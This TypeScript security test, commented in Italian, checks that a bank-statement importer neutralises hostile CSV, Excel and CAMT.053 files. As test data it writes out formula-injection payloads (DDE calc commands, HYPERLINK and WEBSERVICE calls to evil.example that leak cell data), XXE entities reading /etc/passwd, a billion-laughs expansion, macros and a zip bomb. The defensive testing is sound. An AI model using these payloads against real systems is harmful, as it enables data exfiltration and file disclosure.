import {
  BANK_COUNTERPARTY_MAX_LENGTH,
  type BankCsvProfile,
  type BankXlsxProfile,
  type LoadCheck,
  loadCheck,
  normalizeBankText,
  readBankFileRows,
} from '@iconweave/core';
import { readBankCsv, readBankXlsx, readCamt053 } from '@iconweave/integrations';
import { bankCsvBytes, bankXlsxBytes, camt053Xml, FIXTURE_IBANS, type FixtureXlsxCell } from '@iconweave/integrations/testing';
import type { SecurityBench, SecurityScenarioDraft } from '../bench.js';
import { governanceCheck, governanceSnapshot } from '../governance.js';

// File della banca con testi ostili (puntata 81, T08): estratti CSV, Excel e CAMT.053 costruiti qui, letti con i lettori
// veri (`packages/integrations/src/documents/`) e con le regole del profilo di core. Una formula resta testo (nel CSV)
// o vale solo il valore salvato (nell'Excel): mai calcolata. Le causali ostili restano testo, normalizzato con la regola
// di sempre (`normalizeBankText`: caratteri di controllo e spazi ripetuti diventano uno spazio). Le dichiarazioni
// DOCTYPE ed ENTITY fermano il CAMT.053 prima del lettore XML; macro e archivi che si gonfiano fermano l'Excel.

const FORMULAS = ['=HYPERLINK("https://evil.example/?d="&A1;"Clicca")', "+cmd|' /C calc'!A0", '-2+3+cmd|"/C calc"!A0', '@SUM(1+1)*cmd|"/C notepad"!A1', '\t=1+1', '=1+1'];

const COLUMNS = {
  bookingDate: { kind: 'header', header: 'Data' },
  valueDate: null,
  amount: { mode: 'single', amount: { kind: 'header', header: 'Importo' } },
  description: { kind: 'header', header: 'Causale' },
  details: { kind: 'header', header: 'Dettagli' },
  counterparty: { kind: 'header', header: 'Controparte' },
  reference: null,
} as const satisfies BankCsvProfile['columns'];

const CSV_PROFILE: BankCsvProfile = {
  format: 'csv', delimiter: ';', encoding: 'utf-8', headerRow: 1, skipTop: 0, skipBottom: 0, dateFormat: 'dd/mm/yyyy',
  decimalSeparator: ',', thousandsSeparator: '.', columns: COLUMNS,
};
const XLSX_PROFILE: BankXlsxProfile = { ...CSV_PROFILE, format: 'xlsx', sheet: { kind: 'index', index: 1 } };
const HEADER = ['Data', 'Importo', 'Causale', 'Dettagli', 'Controparte', 'Note'];

const shortText = (text: string) => Array.from(text).slice(0, BANK_COUNTERPARTY_MAX_LENGTH).join('');
const xmlEscape = (value: string) => value.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

export async function bankFilesScenario(bench: SecurityBench): Promise<SecurityScenarioDraft> {
  const org = await bench.newOrg('file della banca');
  const before = await governanceSnapshot(bench.db, org.organizationId);
  const checks: LoadCheck[] = [];
  const notes: string[] = [];
  let cases = 0;
  const texts = [...bench.texts.map((t) => t.text), ...FORMULAS];

  // 1. CSV: testi ostili e formule in causale, dettagli e controparte ⇒ testo letterale (normalizzato), mai calcolato.
  const csvRows = texts.map((text, i) => [`${String((i % 28) + 1).padStart(2, '0')}/10/2026`, '-1,00', text, text, shortText(text), text]);
  const csvRead = readBankCsv(bankCsvBytes([HEADER, ...csvRows]), { delimiter: ';', encoding: 'utf-8' });
  const csvMovements = csvRead.ok ? readBankFileRows(CSV_PROFILE, csvRead.rows) : null;
  let csvLiteral = 0;
  if (csvMovements?.ok) {
    csvMovements.movements.forEach((m, i) => {
      const text = texts[i] ?? '';
      if (m.remittance === normalizeBankText(text) && m.details === normalizeBankText(text) && m.counterpartyName === normalizeBankText(shortText(text)) && m.amount === '-1.00') {
        csvLiteral += 1;
      }
    });
  }
  cases += texts.length;
  checks.push(
    loadCheck('CSV_READ', 'CSV con testi ostili e formule letto (righe e movimenti)', `${texts.length + 1}/${texts.length}`, `${csvRead.ok ? csvRead.rows.length : 0}/${csvMovements?.ok ? csvMovements.movements.length : 0}`),
    loadCheck('CSV_TEXT_LITERAL', 'Causale, dettagli e controparte uguali al testo del file (solo spazi normalizzati)', texts.length, csvLiteral),
  );

  // Una formula nella colonna dell'importo non si calcola: la riga non si legge.
  const amountFormulas = ['=1+1', '-2+3', '+2+3', '@SUM(1;2)', '=HYPERLINK("https://evil.example")'];
  let amountRejected = 0;
  for (const formula of amountFormulas) {
    cases += 1;
    const read = readBankCsv(bankCsvBytes([HEADER, ['01/10/2026', formula, 'Causale', '', '', '']]), { delimiter: ';', encoding: 'utf-8' });
    const rows = read.ok ? readBankFileRows(CSV_PROFILE, read.rows) : null;
    if (rows && !rows.ok) amountRejected += 1;
  }
  checks.push(loadCheck('CSV_AMOUNT_FORMULA_REJECTED', 'Formule nella colonna dell’importo: riga non letta, mai calcolata', amountFormulas.length, amountRejected));

  // 2. Excel: testi come celle di testo, formule col valore salvato (vale solo quello) o senza (errore solo se usate).
  const xlsxRows: FixtureXlsxCell[][] = [
    HEADER,
    ...texts.map((text, i): FixtureXlsxCell[] => [`${String((i % 28) + 1).padStart(2, '0')}/10/2026`, '-1,00', text, { inline: text }, shortText(text), null]),
    ['20/10/2026', { formula: '1+1', value: 7 }, { formula: 'HYPERLINK("https://evil.example","Clicca")', value: 'Clicca' }, null, null, { formula: 'WEBSERVICE("https://evil.example")' }],
  ];
  const xlsxRead = readBankXlsx(bankXlsxBytes({ sheets: [{ name: 'Movimenti', rows: xlsxRows }] }));
  const xlsxMovements = xlsxRead.ok ? readBankFileRows(XLSX_PROFILE, xlsxRead.rows) : null;
  let xlsxLiteral = 0;
  let savedValueOnly = false;
  if (xlsxMovements?.ok) {
    xlsxMovements.movements.forEach((m, i) => {
      const text = texts[i];
      if (text === undefined) {
        savedValueOnly = m.amount === '7.00' && m.remittance === 'Clicca';
        return;
      }
      if (m.remittance === normalizeBankText(text) && m.details === normalizeBankText(text) && m.counterpartyName === normalizeBankText(shortText(text))) xlsxLiteral += 1;
    });
  }
  cases += texts.length + 1;
  checks.push(
    loadCheck('XLSX_READ', 'Excel con testi ostili letto (movimenti)', texts.length + 1, xlsxMovements?.ok ? xlsxMovements.movements.length : 0),
    loadCheck('XLSX_TEXT_LITERAL', 'Testi delle celle uguali al file (solo spazi normalizzati)', texts.length, xlsxLiteral),
    loadCheck('XLSX_SAVED_VALUE_ONLY', 'Formula con valore salvato: vale il valore salvato, mai il calcolo; la formula senza valore in una colonna non usata non conta', true, savedValueOnly),
  );
  const unsaved = readBankXlsx(bankXlsxBytes({ sheets: [{ name: 'A', rows: [HEADER, ['01/10/2026', '-1,00', { formula: 'HYPERLINK("https://evil.example")' }, null, null, null]] }] }));
  const unsavedRows = unsaved.ok ? readBankFileRows(XLSX_PROFILE, unsaved.rows) : null;
  cases += 1;
  checks.push(loadCheck('XLSX_FORMULA_WITHOUT_VALUE', 'Formula senza valore salvato in un campo usato', 'ROW_FORMULA_WITHOUT_VALUE', unsavedRows && !unsavedRows.ok ? unsavedRows.error.code : 'letta'));

  const sheet = [{ name: 'A', rows: [['x']] }];
  const hostileXlsx: [string, Uint8Array, string][] = [
    ['macro VBA', bankXlsxBytes({ sheets: sheet, extraParts: { 'xl/vbaProject.bin': new Uint8Array([1, 2, 3]) } }), 'XLSX_MACRO_FORBIDDEN'],
    ['cartella con macro', bankXlsxBytes({ sheets: sheet, workbookContentType: 'application/vnd.ms-excel.sheet.macroEnabled.main+xml' }), 'XLSX_MACRO_FORBIDDEN'],
    ['archivio che si gonfia', bankXlsxBytes({ sheets: sheet, extraParts: { 'xl/media/zeri.bin': new Uint8Array(5 * 1024 * 1024) } }), 'XLSX_ZIP_BOMB'],
    [
      'entità esterna in una parte',
      bankXlsxBytes({
        sheets: sheet,
        extraParts: {
          'xl/worksheets/sheet1.xml':
            '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="inlineStr"><is><t>&e;</t></is></c></row></sheetData></worksheet>',
        },
      }),
      'FILE_MALFORMED',
    ],
  ];
  let xlsxRejected = 0;
  for (const [, bytes, code] of hostileXlsx) {
    cases += 1;
    const read = readBankXlsx(bytes);
    if (!read.ok && read.error.code === code) xlsxRejected += 1;
  }
  checks.push(loadCheck('XLSX_HOSTILE_REJECTED', 'Excel con macro, archivio che si gonfia o entità esterne: rifiutato col suo codice', hostileXlsx.length, xlsxRejected));

  // 3. CAMT.053: causali e controparti ostili restano testo; DOCTYPE ed ENTITY fermano il file prima di leggerlo.
  const camtTexts = bench.texts.map((t) => t.text);
  const entries = camtTexts.map((text, i) => ({
    amount: '1.00', indicator: 'DBIT' as const, accountServicerRef: `RIF-OSTILE-${i}`, counterpartyName: xmlEscape(shortText(text).slice(0, 70)), remittance: [xmlEscape(text)],
  }));
  const camt = readCamt053(new TextEncoder().encode(camt053Xml({ statements: [{ iban: FIXTURE_IBANS.it, opening: '100.00', closing: (100 - camtTexts.length).toFixed(2), entries }] })));
  let camtLiteral = 0;
  if (camt.ok) {
    camt.document.statements[0]?.entries.forEach((entry, i) => {
      const text = camtTexts[i] ?? '';
      if (entry.remittance === normalizeBankText(text) && entry.counterpartyName === normalizeBankText(shortText(text).slice(0, 70))) camtLiteral += 1;
    });
  }
  cases += camtTexts.length;
  checks.push(
    loadCheck('CAMT_READ', 'CAMT.053 con causali ostili letto', camtTexts.length, camt.ok ? (camt.document.statements[0]?.entries.length ?? 0) : 0),
    loadCheck('CAMT_TEXT_LITERAL', 'Causali e controparti uguali al file (solo spazi normalizzati)', camtTexts.length, camtLiteral),
  );
  const base = camt053Xml({ statements: [{ iban: FIXTURE_IBANS.it, opening: '0.00', closing: '0.00', entries: [] }] });
  const body = base.replace(/^<\?xml[^>]*>\n/, '');
  const dtdCases = [
    `<?xml version="1.0"?>\n<!DOCTYPE Document [<!ENTITY x SYSTEM "file:///etc/passwd">]>\n${body}`,
    `<?xml version="1.0"?>\n<!DOCTYPE Document [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]>\n${body.replace('MSG-PROVA-1', '&c;')}`,
    `<?xml version="1.0"?>\n<!doctype Document SYSTEM "https://evil.example/camt.dtd">\n${body}`,
    `${base.replace('<BkToCstmrStmt>', '<!ENTITY e SYSTEM "https://evil.example/x"><BkToCstmrStmt>')}`,
  ];
  let dtdRejected = 0;
  for (const xml of dtdCases) {
    cases += 1;
    const read = readCamt053(new TextEncoder().encode(xml));
    if (!read.ok && read.error.code === 'CAMT_DTD_FORBIDDEN') dtdRejected += 1;
  }
  checks.push(loadCheck('CAMT_DTD_FORBIDDEN', 'CAMT.053 con DOCTYPE o ENTITY (esterne, «billion laughs», in mezzo al file): fermato prima del lettore', dtdCases.length, dtdRejected));

  // 4. Governo: la lettura dei file non cambia nulla.
  checks.push(governanceCheck(before, await governanceSnapshot(bench.db, org.organizationId)));
  cases += 1;
  notes.push(
    'Le causali e le controparti dei file si normalizzano (caratteri di controllo e spazi ripetuti diventano uno spazio): è la regola di sempre, non una riscrittura del contenuto. I caratteri invisibili restano.',
    'Nel CAMT.053 la controparte di prova è tagliata a 70 caratteri nel file costruito (il campo `Nm` dello standard ne ammette 70).',
    'Il caricamento nel database (POST /bank-statements) non è rifatto qui: la logica sta nel servizio dell’API; lo scenario prova i lettori e le regole del profilo che quel servizio usa.',
    'Il CSV del bilancio gestionale (formule scritte come testo) lo prova lo scenario dell’API.',
  );

  return {
    description:
      'Estratti conto costruiti con testi ostili e formule da foglio di calcolo, letti con i lettori veri: CSV ed Excel con il profilo di lettura, CAMT.053. I testi restano testo (solo spazi normalizzati), le formule non si calcolano mai (nel CSV restano testo, nell’Excel vale il valore salvato; senza valore il campo usato non si legge), un importo scritto come formula ferma la riga. Excel con macro, archivi che si gonfiano o entità esterne e CAMT.053 con DOCTYPE o ENTITY sono rifiutati prima di leggere il contenuto.',
    cases,
    checks,
    notes,
  };
}

